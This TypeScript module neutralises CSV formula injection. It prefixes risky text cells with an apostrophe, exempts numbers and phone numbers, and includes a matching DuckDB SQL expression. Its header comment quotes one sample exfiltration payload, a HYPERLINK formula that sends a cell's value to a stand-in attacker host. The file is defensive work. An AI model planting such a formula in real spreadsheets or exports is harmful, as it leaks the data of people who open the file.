// CSV formula injection: a cell whose text starts with = + - @ (or a tab or carriage return)
// is run as a formula when the CSV is opened in Excel, Sheets or LibreOffice. A crafted value
// such as =HYPERLINK("https://evil.example/?"&A1, "Click") can then leak data or run commands.
//
// Export modes:
//   protect (default): such text cells get a leading apostrophe (OWASP's advice), so a
//     spreadsheet shows them as text. Numbers, including negative ones, are left alone.
//   raw: every value is written exactly as it is, for tools that read CSV as data only.

export type CsvMode = 'protect' | 'raw';

export const CSV_MODE_LABEL: Record<CsvMode, string> = {
  protect: 'Protect: text starting with = + - @ gets a leading \' so spreadsheet apps show it as text',
  raw: 'Exact: write values as they are (only for tools that never run formulas)',
};

const KEY = 'meebi.csvMode';

export function csvMode(): CsvMode {
  try { return localStorage.getItem(KEY) === 'raw' ? 'raw' : 'protect'; } catch { return 'protect'; }
}

export function setCsvMode(m: CsvMode) {
  try { localStorage.setItem(KEY, m); } catch { /* remembered for this visit only */ }
}

const RISKY = /^[=+\-@\t\r]/;
/** a plain number as text ("-12", "+3.5", "-1,234.50", "-5%", "-1e3") is data, not a formula */
const NUMBER = /^[+-]?(\d[\d,]*(\.\d+)?|\.\d+)(e[+-]?\d+)?%?$/i;

/** Would a spreadsheet app run this text as a formula? */
export function isRiskyCsvText(text: string): boolean {
  return RISKY.test(text) && !NUMBER.test(text.trim()) && !PLAIN.test(text);
}
/**
 * + or - followed only by digits, spaces, brackets, dots, slashes and dashes: a phone number
 * ("+91 98765 43210") or a dash for "none". Nothing in it can call a function or read a cell,
 * and an apostrophe would become part of the data in other tools.
 */
const PLAIN = /^[+-][\d\s().\/-]*$/;

/** The text to write for one cell in this mode. */
export function guardCsvText(text: string, mode: CsvMode = 'protect'): string {
  return mode === 'protect' && isRiskyCsvText(text) ? `'${text}` : text;
}

/** Guard every cell of a table; also says how many were changed. */
export function guardCsvRows(rows: string[][], mode: CsvMode = 'protect'): { rows: string[][]; guarded: number } {
  if (mode === 'raw') return { rows, guarded: 0 };
  let guarded = 0;
  const out = rows.map(r => r.map(t => { const g = guardCsvText(t, mode); if (g !== t) guarded++; return g; }));
  return { rows: out, guarded };
}

/**
 * The same protection as guardCsvText, as a DuckDB expression over a text column, for big tables
 * whose CSV DuckDB writes itself (their rows never pass through the page).
 */
export function guardCsvSql(col: string, mode: CsvMode = 'protect'): string {
  if (mode === 'raw') return col;
  const risky = `regexp_matches(${col}, '^[=+\\-@\\t\\r]')`;
  const number = `regexp_matches(trim(${col}), '^[+-]?(\\d[\\d,]*(\\.\\d+)?|\\.\\d+)([eE][+-]?\\d+)?%?$')`;
  const plain = `regexp_matches(${col}, '^[+-][\\d\\s()./-]*$')`;
  return `CASE WHEN ${risky} AND NOT ${number} AND NOT ${plain} THEN '''' || ${col} ELSE ${col} END`;
}
